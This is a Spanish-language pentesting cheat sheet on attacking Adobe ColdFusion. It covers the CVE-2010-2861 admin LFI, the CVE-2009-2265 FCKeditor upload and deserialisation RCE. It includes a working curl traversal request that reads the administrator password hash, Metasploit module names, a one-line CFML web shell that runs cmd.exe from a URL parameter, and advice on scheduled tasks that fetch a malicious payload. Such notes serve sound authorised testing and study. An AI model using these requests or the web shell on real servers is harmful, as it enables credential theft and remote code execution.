---
tags:
  - webapp
  - coldfusion
  - rce
---
## Conceptos Clave (TL;DR)

* ColdFusion (especialmente v8) tiene vulnerabilidades críticas que permiten desde LFI hasta RCE preautenticación; la explotación depende de la versión identificada en la enumeración.
* **CVE-2010-2861**: Directory Traversal / LFI en el panel de administración (v8) que permite leer `password.properties` y robar el hash del administrador.
* **CVE-2009-2265**: Subida de archivos sin autenticar en el FCKeditor incluido, que permite escribir una web shell CFML y obtener RCE.
* **CVE-2017-3066 / deserialización**: RCE vía deserialización en versiones 11/2016; existen módulos de Metasploit para varias de estas.

## Herramientas Clave

* **Metasploit**: Módulos `adobe_coldfusion_*` para explotación automatizada.
* **searchsploit / exploit-db**: PoCs para cada CVE.
* **nc / msfvenom**: Para la reverse shell tras lograr escritura/ejecución.

## Metodología Paso a Paso

### Fase 1: Seleccionar el exploit por versión
Mapear la versión detectada al CVE correspondiente (v8 → LFI del admin o upload del FCKeditor).

### Fase 2: LFI → robo del hash admin (v8)
Explotar el traversal para leer `password.properties`, que contiene el hash SHA1 del administrador; crackearlo o usarlo para autenticarse.

### Fase 3: RCE
Subir una web shell CFML (vía FCKeditor o desde el panel ya autenticado programando una "Scheduled Task" que descargue un payload) y ejecutar comandos.

## Cheat Sheet de Comandos

```bash
# CVE-2010-2861 — LFI para leer el hash del administrador (ColdFusion 8)
curl "http://<TARGET>:8500/CFIDE/administrator/enter.cfm?locale=../../../../../../../../ColdFusion8/lib/password.properties%00en"
# Ruta alternativa del fichero de contraseñas:
#   /opt/coldfusion8/lib/password.properties

# Buscar exploits disponibles
searchsploit coldfusion

# Metasploit — ejemplos de módulos
msf> use exploit/windows/http/coldfusion_fckeditor      # CVE-2009-2265 (upload)
msf> use exploit/multi/http/coldfusion_rds
msf> use auxiliary/scanner/http/coldfusion_locale_traversal  # CVE-2010-2861

# Web shell CFML para ejecución de comandos
# <cfexecute name="cmd.exe" arguments="/c #url.cmd#" timeout="20"></cfexecute>
```

## "Gotchas" y Troubleshooting

* **Hash SHA1 sin salt (v8)**: El hash de `password.properties` es SHA1 del password; se craquea con hashcat modo 100 o se puede reutilizar directamente en el login (el panel hashea en cliente con HMAC usando `salt` del formulario).
* **Null byte `%00`**: El LFI de CVE-2010-2861 depende del null byte para truncar la extensión; funciona en versiones de Java/CF antiguas.
* **Scheduled Tasks**: Con acceso al panel, crear una tarea programada que descargue un `.cfm` malicioso es una vía fiable a RCE cuando el upload directo falla.
* **RCE como SYSTEM**: En Windows, ColdFusion suele correr como SYSTEM/servicio privilegiado, por lo que el RCE a menudo ya es de alto privilegio.
